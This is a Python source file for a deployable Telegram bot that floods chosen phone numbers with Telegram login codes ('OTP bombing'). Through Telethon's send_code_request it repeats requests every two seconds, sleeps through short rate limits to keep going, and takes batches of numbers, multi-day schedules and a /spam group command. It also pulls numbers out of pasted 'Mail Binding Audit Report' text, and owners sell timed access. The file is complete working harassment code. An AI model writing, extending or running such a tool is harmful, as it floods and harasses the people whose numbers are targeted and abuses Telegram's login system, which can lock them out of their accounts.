# language: Python, file: main.py, runtime: Python 3.10+
# Host-ready: reads BOT_TOKEN / API_ID / API_HASH / OWNER_IDS / OWNER_USERNAME /
#             FORCE_CHANNEL / FORCE_GROUP from .env
#
# Features:
#   - single number (legacy): +919876543210
#   - multi number in one message (newline / space separated)
#   - /schedule <days>  (reply to a numbers message, or on same line)
#   - /off              (reply to scheduled message → cancel that schedule)
#   - /unschedule       (cancel ALL your schedules)
#   - start / stop messages preserved per number
#   - better logging + admin error alerts to OWNER_IDS

import asyncio
import json
import logging
import os
import re
import time
import traceback
from collections import defaultdict
from pathlib import Path

from dotenv import load_dotenv
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ChatMemberStatus
from telegram.error import BadRequest, Forbidden, NetworkError
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    ContextTypes,
    filters,
)
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    FloodWaitError,
    PhoneNumberInvalidError,
    PhoneNumberBannedError,
    PhonePasswordFloodError,
)

load_dotenv()

# ─── CONFIG ───────────────────────────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN")
API_ID = int(os.getenv("API_ID", "0"))
API_HASH = os.getenv("API_HASH")
OWNER_USERNAME = os.getenv("OWNER_USERNAME", "jameendar")

OWNER_IDS = {
    int(x.strip())
    for x in os.getenv("OWNER_IDS", "").split(",")
    if x.strip().isdigit()
}

FORCE_CHANNEL = os.getenv("FORCE_CHANNEL", "").strip()
FORCE_GROUP = os.getenv("FORCE_GROUP", "").strip()

if not BOT_TOKEN or not API_ID or not API_HASH:
    raise SystemExit("Missing BOT_TOKEN / API_ID / API_HASH in environment or .env")
if not OWNER_IDS:
    raise SystemExit("Missing OWNER_IDS in environment or .env (at least one owner required)")

MIN_LIMIT_HOURS = 7
SEND_INTERVAL = 2
DATA_FILE = Path("bot_data.json")

# phone extractor: + followed by 8–15 digits (anywhere in text)
PHONE_FIND_RE = re.compile(r"\+\d{8,15}")
PHONE_STRICT_RE = re.compile(r"^\+\d{8,15}$")

# ─── STATE ────────────────────────────────────────────────────────────────────
# active_jobs[user_id][phone] = asyncio.Task
active_jobs: dict[int, dict[str, asyncio.Task]] = defaultdict(dict)

# schedules[user_id][phone] = {"until": unix_ts, "chat_id": int, "task": Task}
schedules: dict[int, dict[str, dict]] = defaultdict(dict)

logging.basicConfig(
    format="%(asctime)s - %(levelname)s - %(name)s - %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("otp_bot")

# silence noisy libs a bit
logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("telethon").setLevel(logging.WARNING)


# ─── PERSISTENCE ──────────────────────────────────────────────────────────────
def load_data() -> dict:
    if DATA_FILE.exists():
        try:
            with open(DATA_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception as e:
            log.error("Failed to load bot_data.json: %s", e)
    return {"access": {}, "open_mode": False, "known_users": [], "schedules": {}}


def save_data(data: dict) -> None:
    try:
        with open(DATA_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        log.error("Failed to save bot_data.json: %s", e)


def get_access() -> dict[str, float]:
    return load_data().get("access", {})


def set_access(access: dict[str, float]) -> None:
    data = load_data()
    data["access"] = access
    save_data(data)


def is_open_mode() -> bool:
    return bool(load_data().get("open_mode", False))


def set_open_mode(value: bool) -> None:
    data = load_data()
    data["open_mode"] = value
    save_data(data)


def get_known_users() -> set[int]:
    data = load_data()
    return {int(x) for x in data.get("known_users", []) if str(x).isdigit()}


def add_known_user(user_id: int) -> None:
    data = load_data()
    users = set(data.get("known_users", []))
    users.add(user_id)
    data["known_users"] = list(users)
    save_data(data)


def is_owner(user_id: int) -> bool:
    return user_id in OWNER_IDS


def has_access(user_id: int) -> bool:
    if is_owner(user_id):
        return True
    if is_open_mode():
        return True
    access = get_access()
    key = str(user_id)
    if key not in access:
        return False
    if time.time() > access[key]:
        del access[key]
        set_access(access)
        return False
    return True


def days_left(user_id: int) -> float:
    access = get_access()
    key = str(user_id)
    if key not in access:
        return 0.0
    remaining = access[key] - time.time()
    return max(0.0, remaining / 86400)


# ─── ADMIN ALERTS ─────────────────────────────────────────────────────────────
async def safe_send(bot, chat_id: int, text: str, retries: int = 5, base_delay: float = 2.0) -> bool:
    """
    Resilient bot.send_message wrapper.
    Retries on transient NetworkError (httpx.ConnectError etc.) with exponential backoff.
    Never raises — returns True on success, False on give-up.
    """
    if not text:
        text = "."
    text = text[:4000]
    delay = base_delay
    for attempt in range(1, retries + 1):
        try:
            await bot.send_message(chat_id, text)
            return True
        except NetworkError as e:
            log.warning(
                "safe_send NetworkError (attempt %d/%d) chat=%s: %s",
                attempt, retries, chat_id, e,
            )
            if attempt >= retries:
                return False
            await asyncio.sleep(delay)
            delay = min(delay * 2.0, 30.0)
        except Forbidden as e:
            log.warning("safe_send Forbidden chat=%s: %s", chat_id, e)
            return False
        except BadRequest as e:
            log.warning("safe_send BadRequest chat=%s: %s", chat_id, e)
            return False
        except Exception as e:
            log.warning("safe_send unexpected chat=%s: %s", chat_id, e)
            return False
    return False


async def alert_owners(bot, text: str) -> None:
    """Send error / important events to all OWNER_IDS. Best-effort."""
    for oid in OWNER_IDS:
        try:
            await safe_send(bot, oid, text)
        except Exception as e:
            log.warning("Could not alert owner %s: %s", oid, e)


def log_exception(context: str, exc: BaseException) -> None:
    log.error("%s: %s\n%s", context, exc, traceback.format_exc())


# ─── FORCE JOIN ───────────────────────────────────────────────────────────────
# NOTE: force-join helpers kept intact but no longer invoked from `gate()`.
# In /open mode every user is allowed straight through.
async def is_member(bot, chat_id_or_username: str, user_id: int) -> bool:
    if not chat_id_or_username:
        return True
    try:
        target = chat_id_or_username
        if "t.me/" in target:
            part = target.split("t.me/")[-1].split("?")[0]
            if part.startswith("+"):
                return True  # private invite – cannot hard-check
            target = "@" + part if not part.startswith("@") else part

        member = await bot.get_chat_member(target, user_id)
        return member.status in (
            ChatMemberStatus.MEMBER,
            ChatMemberStatus.ADMINISTRATOR,
            ChatMemberStatus.OWNER,
            ChatMemberStatus.RESTRICTED,
        )
    except (BadRequest, Forbidden) as e:
        log.warning("Membership check failed for %s / %s: %s", chat_id_or_username, user_id, e)
        return False
    except Exception as e:
        log.warning("Unexpected membership error: %s", e)
        return False


def make_join_link(value: str) -> str | None:
    if not value:
        return None
    value = value.strip()
    if value.startswith("https://t.me/") or value.startswith("http://t.me/"):
        return value
    if value.startswith("@"):
        return f"https://t.me/{value[1:]}"
    if value.startswith("t.me/"):
        return f"https://{value}"
    return None


async def check_force_join(bot, user_id: int) -> tuple[bool, str, InlineKeyboardMarkup | None]:
    if not is_open_mode():
        return True, "", None

    missing = []
    buttons = []

    if FORCE_CHANNEL:
        is_in = await is_member(bot, FORCE_CHANNEL, user_id)
        if not is_in:
            missing.append("channel")
            link = make_join_link(FORCE_CHANNEL)
            if link:
                buttons.append([InlineKeyboardButton("Join Channel", url=link)])

    if FORCE_GROUP:
        is_in = await is_member(bot, FORCE_GROUP, user_id)
        if not is_in:
            missing.append("group")
            link = make_join_link(FORCE_GROUP)
            if link:
                buttons.append([InlineKeyboardButton("Join Group", url=link)])

    if not missing:
        return True, "", None

    msg = "⚠️ You must join the required " + " + ".join(missing) + " first."
    markup = InlineKeyboardMarkup(buttons) if buttons else None
    return False, msg, markup


def access_denied_text() -> str:
    return (
        "🔒 Access denied.\n"
        f"Contact the owner @{OWNER_USERNAME} to get access."
    )


# ─── PHONE HELPERS ────────────────────────────────────────────────────────────
def extract_phones(text: str) -> list[str]:
    """Pull every +digits number from free text, audit reports, mixed lines."""
    if not text:
        return []
    cleaned = (
        text.replace("\u00a0", " ")
        .replace("\u200b", "")
        .replace("\ufeff", "")
    )
    found = PHONE_FIND_RE.findall(cleaned)
    seen = set()
    out = []
    for num in found:
        if num not in seen:
            seen.add(num)
            out.append(num)
    return out


def message_text(msg) -> str:
    if not msg:
        return ""
    parts = []
    if msg.text:
        parts.append(msg.text)
    if msg.caption:
        parts.append(msg.caption)
    return "\n".join(parts)


def is_valid_phone(text: str) -> bool:
    return bool(PHONE_STRICT_RE.match(text.strip()))


# ─── WORKER (one number) ──────────────────────────────────────────────────────
async def otp_worker(user_id: int, phone: str, chat_id: int, bot, until_ts: float | None = None):
    """
    Keep sending OTP for `phone` until:
      - long floodwait (>= MIN_LIMIT_HOURS)
      - invalid/banned number
      - task cancelled (/stop or schedule expired)
      - until_ts reached (schedule end)
    Never crashes on transient network errors — backs off and retries.
    """
    log.info("Worker START user=%s phone=%s until=%s", user_id, phone, until_ts)
    try:
        while True:
            if until_ts is not None and time.time() >= until_ts:
                await safe_send(
                    bot, chat_id,
                    f"⏰ Schedule ended for {phone}.\nOTP sending stopped.",
                )
                log.info("Schedule expired user=%s phone=%s", user_id, phone)
                break

            client = TelegramClient(StringSession(), API_ID, API_HASH)
            should_stop = False
            should_wait_s = 0

            try:
                await client.connect()
                await client.send_code_request(phone)
                log.info("OTP sent → %s (user %s)", phone, user_id)

            except FloodWaitError as e:
                wait = int(getattr(e, "seconds", 0) or 0)
                hours = wait / 3600.0
                if hours >= MIN_LIMIT_HOURS:
                    await safe_send(bot, chat_id, (
                        f"🚫 OTP Sending Stopped!\n"
                        f"Number: {phone}\n"
                        f"Error: Telegram Rate Limit (FloodWait)\n"
                        f"Wait required: ~{hours:.1f} hours ({wait} seconds)\n"
                        f"Stopping the process."
                    ))
                    log.warning("Long FloodWait user=%s phone=%s hours=%.1f", user_id, phone, hours)
                    should_stop = True
                else:
                    log.info(
                        "Short FloodWait %ss (%.2fh) on %s — silent sleep then resume",
                        wait, hours, phone,
                    )
                    should_wait_s = max(1, wait)

            except PhonePasswordFloodError as e:
                wait = int(getattr(e, "seconds", 0) or 0)
                if wait <= 0:
                    m = re.search(r"(\d+)\s*(second|minute|hour|day)", str(e), re.I)
                    if m:
                        n = int(m.group(1))
                        unit = m.group(2).lower()
                        wait = n * {"second": 1, "minute": 60, "hour": 3600, "day": 86400}[unit]
                if wait <= 0:
                    await safe_send(bot, chat_id, (
                        f"🚫 OTP Sending Stopped!\n"
                        f"Number: {phone}\n"
                        f"Error: PhonePasswordFloodError — too many login attempts.\n"
                        f"Wait required: unknown (Telegram did not return a timer).\n"
                        f"Stopping the process."
                    ))
                    log.warning("PhonePasswordFlood (no timer) user=%s phone=%s err=%s", user_id, phone, e)
                    should_stop = True
                else:
                    hours = wait / 3600.0
                    if hours >= MIN_LIMIT_HOURS:
                        await safe_send(bot, chat_id, (
                            f"🚫 OTP Sending Stopped!\n"
                            f"Number: {phone}\n"
                            f"Error: PhonePasswordFloodError — too many login attempts.\n"
                            f"Wait required: ~{hours:.1f} hours ({wait} seconds)\n"
                            f"Stopping the process."
                        ))
                        log.warning(
                            "Long PhonePasswordFlood user=%s phone=%s hours=%.1f",
                            user_id, phone, hours,
                        )
                        should_stop = True
                    else:
                        log.info(
                            "Short PhonePasswordFlood %ss (%.2fh) on %s — silent sleep then resume",
                            wait, hours, phone,
                        )
                        should_wait_s = max(1, wait)

            except (PhoneNumberInvalidError, PhoneNumberBannedError) as e:
                await safe_send(bot, chat_id, f"❌ {phone} rejected by Telegram: {e}")
                log.warning("Number rejected user=%s phone=%s err=%s", user_id, phone, e)
                should_stop = True

            except asyncio.CancelledError:
                raise

            except (NetworkError, OSError, ConnectionError) as ex:
                # transient network blip (httpx.ConnectError, socket reset, etc.)
                log.warning("Network error on %s: %s — backing off 5s", phone, ex)
                should_wait_s = 5

            except Exception as ex:
                log_exception(f"Transient error on {phone}", ex)
                await safe_send(bot, chat_id, f"⚠️ Transient error on {phone}: {type(ex).__name__}")
                should_wait_s = 5

            finally:
                try:
                    await client.disconnect()
                except Exception:
                    pass

            if should_stop:
                break
            if should_wait_s > 0:
                await asyncio.sleep(should_wait_s)
                continue

            await asyncio.sleep(SEND_INTERVAL)

    except asyncio.CancelledError:
        log.info("Worker CANCELLED user=%s phone=%s", user_id, phone)
        raise
    except Exception as ex:
        log_exception(f"Worker crashed user={user_id} phone={phone}", ex)
        await safe_send(bot, chat_id, f"❌ Worker crashed for {phone}: {type(ex).__name__}: {ex}")
        await alert_owners(
            bot,
            f"🔥 Worker crash\nUser: {user_id}\nPhone: {phone}\n{type(ex).__name__}: {ex}",
        )
    finally:
        if phone in active_jobs.get(user_id, {}):
            del active_jobs[user_id][phone]
            if not active_jobs[user_id]:
                del active_jobs[user_id]
        if phone in schedules.get(user_id, {}):
            del schedules[user_id][phone]
            if not schedules[user_id]:
                del schedules[user_id]
        log.info("Worker END user=%s phone=%s", user_id, phone)


# ─── JOB CONTROL ──────────────────────────────────────────────────────────────
async def start_job(
    user_id: int,
    phone: str,
    chat_id: int,
    bot,
    until_ts: float | None = None,
) -> str:
    phone = phone.strip()
    if not is_valid_phone(phone):
        return (
            "❌ Invalid phone number format. "
            "Please include the country code (e.g., +919876543210)."
        )

    if phone in active_jobs.get(user_id, {}):
        return (
            f"⚠️ You are already bombing {phone}! "
            f"To stop it, use /stop {phone}."
        )

    task = asyncio.create_task(otp_worker(user_id, phone, chat_id, bot, until_ts=until_ts))
    active_jobs[user_id][phone] = task

    if until_ts:
        schedules[user_id][phone] = {
            "until": until_ts,
            "chat_id": chat_id,
            "task": task,
        }
        days = max(0.0, (until_ts - time.time()) / 86400)
        return (
            f"🚀 Started sending OTPs to {phone}!\n"
            f"📅 Scheduled for ~{days:.1f} day(s).\n"
            f"I will keep sending every {SEND_INTERVAL} seconds until a ≥{MIN_LIMIT_HOURS}h "
            f"limit is reached, the schedule ends, or you use /stop / /off."
        )

    return (
        f"🚀 Started sending OTPs to {phone}!\n"
        f"I will keep sending every {SEND_INTERVAL} seconds until a ≥{MIN_LIMIT_HOURS}h "
        f"limit is reached or you use /stop."
    )


async def start_jobs_multi(
    user_id: int,
    phones: list[str],
    chat_id: int,
    bot,
    until_ts: float | None = None,
) -> str:
    if not phones:
        return "❌ No valid phone numbers found."

    lines = []
    for phone in phones:
        reply = await start_job(user_id, phone, chat_id, bot, until_ts=until_ts)
        lines.append(reply)
        await asyncio.sleep(0.15)

    if len(phones) == 1:
        return lines[0]

    header = f"📦 Processed {len(phones)} number(s):\n\n"
    return header + "\n\n".join(lines)


async def stop_jobs(user_id: int, phone: str | None = None) -> str:
    jobs = active_jobs.get(user_id, {})
    if not jobs:
        return "⚠️ No active processes found for you."

    if phone:
        phone = phone.strip()
        task = jobs.pop(phone, None)
        if task is None:
            return f"⚠️ No active process found for {phone}."
        task.cancel()
        try:
            await task
        except asyncio.CancelledError:
            pass
        if not jobs:
            del active_jobs[user_id]
        if phone in schedules.get(user_id, {}):
            del schedules[user_id][phone]
            if not schedules[user_id]:
                del schedules[user_id]
        return f"🛑 Stopped sending OTP on {phone}."

    numbers = list(jobs.keys())
    count = len(numbers)
    for t in list(jobs.values()):
        t.cancel()
    for t in list(jobs.values()):
        try:
            await t
        except asyncio.CancelledError:
            pass
    del active_jobs[user_id]
    if user_id in schedules:
        del schedules[user_id]

    if count == 1:
        return f"🛑 Stopped sending OTP on {numbers[0]}."
    return f"🛑 Stopped {count} active OTP process(es):\n" + "\n".join(f"• {n}" for n in numbers)


# ─── ACCESS GATE ──────────────────────────────────────────────────────────────
async def gate(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    uid = update.effective_user.id
    add_known_user(uid)

    if is_owner(uid):
        return True

    # /open mode → everyone allowed, no force-join check
    if is_open_mode():
        return True

    if not has_access(uid):
        await update.message.reply_text(access_denied_text())
        return False
    return True


# ─── HANDLERS ─────────────────────────────────────────────────────────────────
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    add_known_user(uid)

    if not await gate(update, context):
        return

    text = (
        "👋 Welcome to the OTP Bot.\n\n"
        "This bot sends OTPs to phone number(s) every 2 seconds until a long rate-limit is hit.\n\n"
        "📌 Private chat:\n"
        "  • one number:  +919876543210\n"
        "  • many numbers (new line or space):\n"
        "      +12025550192\n"
        "      +919876543210\n"
        "  • Mail Binding Audit Report (paste or forward) — all +numbers pulled automatically\n\n"
        "📌 Group chat: /spam +919876543210\n"
        "               /spam +12025550192 +919876543210\n\n"
        "/stop — stop all your jobs\n"
        "/stop +919876543210 — stop one number\n\n"
        "📅 Schedule (run until N days):\n"
        "  • reply / tag a numbers or audit report with /schedule 3\n"
        "  • or: /schedule 3 +12025550192 +919876543210\n"
        "  • /off  (reply / tag same message) — stop those numbers\n"
        "  • /unschedule — stop ALL your scheduled / active jobs\n"
    )
    if is_owner(uid):
        text += (
            "\n── Owner commands ──\n"
            "/adduser <user_id> <days>\n"
            "/removeuser <user_id>\n"
            "/showuser\n"
            "/open  — allow everyone (force-join still required)\n"
            "/lock  — restrict to accessed users only\n"
            "/broadcast <message>  — send to all known users\n"
        )
    await update.message.reply_text(text)


async def cmd_spam(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return

    raw = " ".join(context.args) if context.args else ""
    phones = extract_phones(raw)
    if not phones:
        await update.message.reply_text(
            "Usage:\n"
            "/spam +919876543210\n"
            "/spam +12025550192 +919876543210"
        )
        return

    reply = await start_jobs_multi(
        update.effective_user.id,
        phones,
        update.effective_chat.id,
        context.bot,
    )
    await update.message.reply_text(reply)


async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return

    phone = None
    if context.args:
        phones = extract_phones(" ".join(context.args))
        phone = phones[0] if phones else context.args[0]
    reply = await stop_jobs(update.effective_user.id, phone)
    await update.message.reply_text(reply)


async def plain_phone(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Private chat: accept one or many numbers in a single message."""
    if update.effective_chat.type != "private":
        return
    if not await gate(update, context):
        return

    text = (update.message.text or "").strip()
    phones = extract_phones(text)
    if not phones:
        return

    reply = await start_jobs_multi(
        update.effective_user.id,
        phones,
        update.effective_chat.id,
        context.bot,
    )
    await update.message.reply_text(reply)


async def cmd_schedule(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return

    args = context.args or []
    if not args:
        await update.message.reply_text(
            "Usage:\n"
            "1) Send numbers, then reply to that message with:\n"
            "   /schedule 3\n"
            "2) Or one line:\n"
            "   /schedule 3 +12025550192 +919876543210"
        )
        return

    try:
        days = float(args[0])
        if days <= 0:
            raise ValueError("days must be > 0")
    except ValueError:
        await update.message.reply_text("First argument must be a positive number of days.")
        return

    rest = " ".join(args[1:])
    phones = extract_phones(rest)

    if update.message.reply_to_message:
        replied = message_text(update.message.reply_to_message)
        phones.extend(extract_phones(replied))

    seen = set()
    uniq = []
    for p in phones:
        if p not in seen:
            seen.add(p)
            uniq.append(p)
    phones = uniq

    if not phones:
        await update.message.reply_text(
            "No phone numbers found.\n"
            "Reply / tag a numbers or Mail Binding report with /schedule <days>\n"
            "or write: /schedule <days> +12025550192 ..."
        )
        return

    until_ts = time.time() + days * 86400
    for p in phones:
        if p in active_jobs.get(update.effective_user.id, {}):
            await stop_jobs(update.effective_user.id, p)

    reply = await start_jobs_multi(
        update.effective_user.id,
        phones,
        update.effective_chat.id,
        context.bot,
        until_ts=until_ts,
    )
    await update.message.reply_text(reply)


async def cmd_off(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return

    phones: list[str] = []
    if update.message.reply_to_message:
        replied = message_text(update.message.reply_to_message)
        phones = extract_phones(replied)

    if context.args:
        phones.extend(extract_phones(" ".join(context.args)))

    seen = set()
    uniq = []
    for p in phones:
        if p not in seen:
            seen.add(p)
            uniq.append(p)
    phones = uniq

    if not phones:
        await update.message.reply_text(
            "Reply to a numbers message with /off\n"
            "or: /off +12025550192 +919876543210"
        )
        return

    lines = []
    for p in phones:
        lines.append(await stop_jobs(update.effective_user.id, p))
    await update.message.reply_text("\n".join(lines))


async def cmd_unschedule(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context):
        return
    reply = await stop_jobs(update.effective_user.id, phone=None)
    await update.message.reply_text(reply)


# ─── OWNER COMMANDS ───────────────────────────────────────────────────────────
async def cmd_adduser(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    if not context.args or len(context.args) < 2:
        await update.message.reply_text("Usage: /adduser <user_id> <days>")
        return
    try:
        uid = int(context.args[0])
        days = float(context.args[1])
    except ValueError:
        await update.message.reply_text("user_id and days must be numbers.")
        return

    access = get_access()
    access[str(uid)] = time.time() + days * 86400
    set_access(access)
    add_known_user(uid)
    await update.message.reply_text(f"✅ User {uid} granted access for {days} day(s).")


async def cmd_removeuser(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: /removeuser <user_id>")
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("user_id must be a number.")
        return

    access = get_access()
    if str(uid) in access:
        del access[str(uid)]
        set_access(access)
        await update.message.reply_text(f"✅ User {uid} removed.")
    else:
        await update.message.reply_text(f"⚠️ User {uid} was not in the access list.")


async def cmd_showuser(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    access = get_access()
    if not access:
        await update.message.reply_text("No users in access list.")
        return
    lines = []
    now = time.time()
    for uid, exp in access.items():
        left = max(0.0, (exp - now) / 86400)
        lines.append(f"• {uid} — {left:.1f} day(s) left")
    await update.message.reply_text("Access list:\n" + "\n".join(lines))


async def cmd_open(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    set_open_mode(True)
    await update.message.reply_text(
        "✅ Bot is now OPEN.\n"
        "Anyone can use it — no join requirement."
    )


async def cmd_lock(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return
    set_open_mode(False)
    await update.message.reply_text(
        "🔒 Bot is now LOCKED.\n"
        "Only owners and users added with /adduser can use it."
    )


async def cmd_broadcast(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_owner(update.effective_user.id):
        return

    text = " ".join(context.args).strip() if context.args else ""
    if not text and update.message.reply_to_message:
        text = update.message.reply_to_message.text or update.message.reply_to_message.caption or ""
    if not text:
        await update.message.reply_text(
            "Usage:\n"
            "/broadcast <message>\n"
            "or reply to a message with /broadcast"
        )
        return

    users = get_known_users()
    for uid_str in get_access():
        users.add(int(uid_str))
    users.update(OWNER_IDS)

    sent = 0
    failed = 0
    for uid in users:
        ok = await safe_send(context.bot, uid, text, retries=2, base_delay=1.0)
        if ok:
            sent += 1
        else:
            failed += 1
        await asyncio.sleep(0.05)

    await update.message.reply_text(f"📣 Broadcast done. Sent: {sent} | Failed: {failed}")


async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    """Global error handler → log + alert owners."""
    err = context.error
    log_exception("Unhandled bot error", err if isinstance(err, BaseException) else Exception(str(err)))
    try:
        await alert_owners(
            context.bot,
            f"🔥 Unhandled error\n{type(err).__name__}: {err}",
        )
    except Exception:
        pass


# ─── MAIN ─────────────────────────────────────────────────────────────────────
def main():
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("spam", cmd_spam))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("schedule", cmd_schedule))
    app.add_handler(CommandHandler("off", cmd_off))
    app.add_handler(CommandHandler(["unschedule", "unshedule"], cmd_unschedule))
    app.add_handler(CommandHandler("adduser", cmd_adduser))
    app.add_handler(CommandHandler("removeuser", cmd_removeuser))
    app.add_handler(CommandHandler("showuser", cmd_showuser))
    app.add_handler(CommandHandler("open", cmd_open))
    app.add_handler(CommandHandler("lock", cmd_lock))
    app.add_handler(CommandHandler("broadcast", cmd_broadcast))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, plain_phone))

    app.add_error_handler(on_error)

    log.info("Bot starting… owners=%s", OWNER_IDS)
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
